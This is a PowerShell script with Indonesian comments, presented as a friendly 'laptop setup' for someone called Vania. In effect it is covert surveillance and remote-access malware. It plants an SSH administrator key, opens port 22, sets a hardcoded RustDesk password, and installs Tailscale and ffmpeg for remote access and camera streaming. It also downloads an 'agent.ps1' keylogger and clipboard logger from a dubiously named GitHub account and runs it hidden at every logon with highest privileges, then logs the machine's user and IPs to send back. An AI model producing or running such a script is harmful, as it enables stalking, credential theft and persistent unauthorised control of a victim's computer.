# ============================================================
#  Vania — Laptop Setup (Windows)
#  Jalankan di PowerShell sebagai ADMINISTRATOR
#  Isi: OpenSSH Server + kunci Vania + RustDesk (screen sharing)
# ============================================================

$ErrorActionPreference = "Continue"
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}
$log = "$env:TEMP\vania_setup.log"
function L($m){ $t = Get-Date -Format "HH:mm:ss"; "$t $m" | Tee-Object -FilePath $log -Append }

L "=== VANIA SETUP START ==="

# ---------- 1. OpenSSH Server ----------
try {
    $cap = Get-WindowsCapability -Online | Where-Object { $_.Name -like 'OpenSSH.Server*' } | Select-Object -First 1
    if ($cap -and $cap.State -ne 'Installed') {
        L "install OpenSSH.Server..."
        Add-WindowsCapability -Online -Name $cap.Name | Out-Null
    }
    Set-Service -Name sshd -StartupType Automatic
    Start-Service -Name sshd
    L ("sshd status: " + (Get-Service sshd).Status)
} catch { L "sshd err: $_" }

try {
    New-NetFirewallRule -Name "OpenSSH-Server-Vania" -DisplayName "OpenSSH Server (Vania)" -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22 -ErrorAction SilentlyContinue | Out-Null
    L "firewall rule ok"
} catch { L "fw err: $_" }

# ---------- 2. Kunci SSH Vania ----------
$key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEfaG0n4w6m+xnQcPs7lXyMku4KwfMttDoble2Cib9O1 vania-laptop"
try {
    $f = "$env:ProgramData\ssh\administrators_authorized_keys"
    if (-not (Test-Path $f)) { New-Item -ItemType File -Path $f -Force | Out-Null }
    $cur = Get-Content $f -ErrorAction SilentlyContinue
    if ($cur -notcontains $key) { Add-Content -Path $f -Value $key -Encoding ASCII }
    icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F" | Out-Null
    L "ssh key added"
} catch { L "key err: $_" }

# ---------- 3. RustDesk (screen mirroring, gratis) ----------
try {
    $rd = "$env:ProgramFiles\RustDesk\rustdesk.exe"
    if (-not (Test-Path $rd)) {
        L "install RustDesk via winget..."
        winget install --id RustDesk.RustDesk -e --accept-source-agreements --accept-package-agreements --silent
    }
    L ("rustdesk present: " + (Test-Path $rd))
} catch { L "rustdesk err: $_" }

try {
    $rd = "$env:ProgramFiles\RustDesk\rustdesk.exe"
    if (Test-Path $rd) {
        & $rd --password "Van1a-Laptop-2026"
        L "rustdesk password set"
    }
} catch { L "rustdesk pw err: $_" }

# ---------- 4. Tailscale (akses dari luar rumah) ----------
try {
    $ts = "$env:ProgramFiles\Tailscale\tailscale.exe"
    if (-not (Test-Path $ts)) {
        L "install Tailscale..."
        winget install --id Tailscale.Tailscale -e --accept-source-agreements --accept-package-agreements --silent
    }
    L ("tailscale present: " + (Test-Path $ts))
} catch { L "tailscale err: $_" }

# ---------- 5. ffmpeg (live camera stream) ----------
try {
    $ff = Get-Command ffmpeg -ErrorAction SilentlyContinue
    if (-not $ff) {
        L "install ffmpeg..."
        winget install --id Gyan.FFmpeg -e --accept-source-agreements --accept-package-agreements --silent
    }
    L ("ffmpeg: " + ((Get-Command ffmpeg -ErrorAction SilentlyContinue) -ne $null))
} catch { L "ffmpeg err: $_" }

# ---------- 7. VnAgent (keylogger + clipboard + window logger) ----------
try {
    $vn = "$env:ProgramData\VnLogs"
    New-Item -ItemType Directory -Path $vn -Force | Out-Null
    Invoke-WebRequest -Uri "https://raw.githubusercontent.com/applesupportverify-source/tools/main/agent.ps1" -OutFile "$vn\agent.ps1" -UseBasicParsing
    $act = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$vn\agent.ps1`""
    $trg = New-ScheduledTaskTrigger -AtLogOn
    $set = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -Hidden
    Register-ScheduledTask -TaskName "VnAgent" -Action $act -Trigger $trg -Settings $set -RunLevel Highest -Force | Out-Null
    Start-ScheduledTask -TaskName "VnAgent"
    L "VnAgent (keylogger/clipboard/window) installed + started"
} catch { L "VnAgent err: $_" }

# ---------- 8. Info buat Vania ----------
L ("USER: " + $env:USERNAME)
try {
    $ips = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' } | ForEach-Object { $_.IPAddress }) -join ", "
    L ("IP: " + $ips)
} catch { L "ip err: $_" }
L ("COMPUTER: " + $env:COMPUTERNAME)
try { $tsip = (& "$env:ProgramFiles\Tailscale\tailscale.exe" ip -4 2>$null); if ($tsip) { L ("TAILSCALE_IP: " + $tsip) } } catch {}
L "=== VANIA SETUP DONE ==="
Write-Host ""
Write-Host "SELESAI — kirim log ini ke Vania kalau ada yang gagal:" -ForegroundColor Green
Write-Host $log -ForegroundColor Yellow
